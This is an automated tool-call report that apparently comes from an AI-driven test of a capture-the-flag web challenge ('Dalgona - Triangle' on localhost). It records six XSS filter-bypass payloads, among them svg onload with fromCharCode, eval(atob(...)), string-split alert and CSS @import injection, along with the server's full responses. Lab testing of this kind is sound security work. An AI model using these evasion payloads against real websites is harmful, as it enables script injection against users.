# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-1-1
- **Identifier**: bypass_xss_css_and_js_variants
- **Call ID**: 3ETFCc0890PDgoTmKUrT7qJXYXX

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32825
concurrent: 6
delay-seconds: 0
https: auto
keyword: XSS
max-body-size: 4096
method: GET
paths: |-
    /page?name=%22%3E%3Csvg/onload=alert(String.fromCharCode(88,83,83))%3E
    /page?name=%22%3E%3Csvg/onload=window['al'+'ert'](String.fromCharCode(88,83,83))%3E
    /page?name=%22%3E%3Clink/rel=stylesheet/href='static/css/xss/xss11.css'%3E
    /page?name=%22%3E%3Cstyle%3E@import'static/css/xss/xss11.css';%3C/style%3E
    /page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E
    /page?name=%22%3E%3Csvg/onload=setTimeout(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41),0)%3E
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 6
[info] Concurrency: 6, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [5/6] /page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E -> Status: 200, Size: 1043 bytes
[info] [2/6] /page?name=%22%3E%3Csvg/onload=window['al'+'ert'](String.fromCharCode(88,83,83))%3E -> Status: 200, Size: 1062 bytes
[info] [6/6] /page?name=%22%3E%3Csvg/onload=setTimeout(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41),0)%3E -> Status: 200, Size: 1087 bytes
[info] [3/6] /page?name=%22%3E%3Clink/rel=stylesheet/href='static/css/xss/xss11.css'%3E -> Status: 200, Size: 1053 bytes
[info] [4/6] /page?name=%22%3E%3Cstyle%3E@import'static/css/xss/xss11.css';%3C/style%3E -> Status: 200, Size: 947 bytes
[info] [1/6] /page?name=%22%3E%3Csvg/onload=alert(String.fromCharCode(88,83,83))%3E -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 6, Success: 6, Filtered: 0, Errors: 0
[info] Request #5: Found keyword 'XSS' in response
[info] Request #2: Found keyword 'XSS' in response
[info] Request #6: Found keyword 'XSS' in response
[info] Request #3: Found keyword 'XSS' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-4222264891.txt
[info] === Batch HTTP Request Results ===
Total Requests: 6
Successful: 6
Filtered: 0
Errors: 0

--- Request #5 ---
Path: /page?name=%22%3E%3Csvg/onload=eval(atob('YWxlcnQoJ1hTUycp'))%3E
Status: 200
Size: 1043 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:47 GMT
Content-Length: 1043


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=eval(atob('YWxlcnQoJ1hTUycp'))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=eval(atob('YWxlcnQoJ1hTUycp'))>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
Path: /page?name=%22%3E%3Csvg/onload=window['al'+'ert'](String.fromCharCode(88,83,83))%3E
Status: 200
Size: 1062 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:49 GMT
Content-Length: 1062


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window['al' 'ert'](String.fromCharCode(88,83,83))>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=window['al' 'ert'](String.fromCharCode(88,83,83))>">
  24 |                 </form>
  25 |             </div>


--- Request #6 ---
Path: /page?name=%22%3E%3Csvg/onload=setTimeout(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41),0)%3E
Status: 200
Size: 1087 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:49 GMT
Content-Length: 1087


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">vg/onload=setTimeout(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41),0)>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">vg/onload=setTimeout(String.fromCharCode(97,108,101,114,116,40,39,88,83,83,39,41),0)>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
Path: /page?name=%22%3E%3Clink/rel=stylesheet/href='static/css/xss/xss11.css'%3E
Status: 200
Size: 1053 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:49 GMT
Content-Length: 1053


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="">ink/rel=stylesheet/href='static/css/xss/xss11.css'>">
                </form>
            </div>
        </div>
    </html>


Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="">ink/rel=stylesheet/href='static/css/xss/xss11.css'>">
  24 |                 </form>
  25 |             </div>


--- Request #4 ---
Path: /page?name=%22%3E%3Cstyle%3E@import'static/css/xss/xss11.css';%3C/style%3E
Status: 200
Size: 947 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:50 GMT
Content-Length: 947


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." value="">tyle>@import'static/css/xss/xss11.css';style>">
                </form>
            </div>
        </div>
    </html>


--- Request #1 ---
Path: /page?name=%22%3E%3Csvg/onload=alert(String.fromCharCode(88,83,83))%3E
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Sun, 31 May 2026 02:28:50 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 5      /page?name=%22%3E%3Csvg/onload=eval(atob('YWx...   200      1043      
[info] 2      /page?name=%22%3E%3Csvg/onload=window['al'+'e...   200      1062      
[info] 6      /page?name=%22%3E%3Csvg/onload=setTimeout(Str...   200      1087      
[info] 3      /page?name=%22%3E%3Clink/rel=stylesheet/href=...   200      1053      
[info] 4      /page?name=%22%3E%3Cstyle%3E@import'static/cs...   200      947       
[info] 1      /page?name=%22%3E%3Csvg/onload=alert(String.f...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
